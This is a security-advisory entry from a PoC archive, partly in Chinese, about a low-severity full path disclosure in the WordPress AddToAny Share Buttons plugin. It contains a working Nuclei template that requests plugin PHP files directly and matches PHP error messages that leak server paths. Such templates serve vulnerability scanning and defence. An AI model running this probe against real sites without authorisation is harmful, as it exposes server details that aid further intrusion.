---
title: 'wp-add-to-any-fpd: WordPress AddToAny Share Buttons Plugin - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress AddToAny Share Buttons Plugin
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-add-to-any-fpd.yaml
biupoc_url: https://poc.biu.life/ti/WHtxqD3ER294FvVbf8NWAy5Waq4bLK0LoU681Xp6aBB8zrNtx_e6D--8vbPxNenmIKlszKUnP1yI_dUQz79-LunRDE3bAa3XMZmc5RSIqhv5WxqMWX083FqfLHFwE03QAJc4Ig
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-addtoany-share-buttons-plugin-full-path-disclosure_28400
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-add-to-any-fpd.yaml
- https://s4e.io/tools/wordpress-addtoany-share-buttons-plugin-full-path-disclosure-scanner
- https://cve.imfht.com/poc_detail/b78b1cf44d3eb8cc5fd290273b3d8c30b1c424e5
- https://wpscan.com/vulnerability/469e8aa7-b689-438c-8421-fba8ae5972fb/
---

# wp-add-to-any-fpd: WordPress AddToAny Share Buttons Plugin - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WHtxqD3ER294FvVbf8NWAy5Waq4bLK0LoU681Xp6aBB8zrNtx_e6D--8vbPxNenmIKlszKUnP1yI_dUQz79-LunRDE3bAa3XMZmc5RSIqhv5WxqMWX083FqfLHFwE03QAJc4Ig) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress AddToAny Share Buttons Plugin
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The AddToAny Share Buttons plugin for WordPress was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated access to the full application path.

## PoC

```yaml
id: wp-add-to-any-fpd

info:
  name: WordPress AddToAny Share Buttons Plugin - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    The AddToAny Share Buttons plugin for WordPress was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated access to the full application path.
  reference:
    - https://wordpress.org/plugins/add-to-any/
  metadata:
    max-request: 5
    vendor: wordpress
    product: add-to-any
    fofa-query: body="/wp-content/plugins/add-to-any/"
  tags: wordpress,wp,wp-plugin,fpd,disclosure,add-to-any,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/add-to-any/add-to-any.php"
      - "{{BaseURL}}/wp-content/plugins/add-to-any/addtoany.php"
      - "{{BaseURL}}/wp-content/plugins/add-to-any/includes/addtoany.class.php"
      - "{{BaseURL}}/wp-content/plugins/add-to-any/admin/class-addtoany-admin.php"
      - "{{BaseURL}}/wp-content/plugins/add-to-any/admin/settings.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "add-to-any")'
        condition: and
# digest: 490a0046304402207023f4336a13cfbd784c3da0f4775e6e8af071f406cb7eb88d9346741e88a464022006b025f4ad48b9d88f06ebd2aebf3ca2c5db2eb65a6287aa99146d301f963338:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-add-to-any-fpd-wordpress-addtoany-share-buttons-plugin-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-add-to-any-fpd-wordpress-addtoany-share-buttons-plugin-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-add-to-any-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-addtoany-share-buttons-plugin-full-path-disclosure_28400
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-add-to-any-fpd.yaml
- https://s4e.io/tools/wordpress-addtoany-share-buttons-plugin-full-path-disclosure-scanner
- https://cve.imfht.com/poc_detail/b78b1cf44d3eb8cc5fd290273b3d8c30b1c424e5
- https://wpscan.com/vulnerability/469e8aa7-b689-438c-8421-fba8ae5972fb/
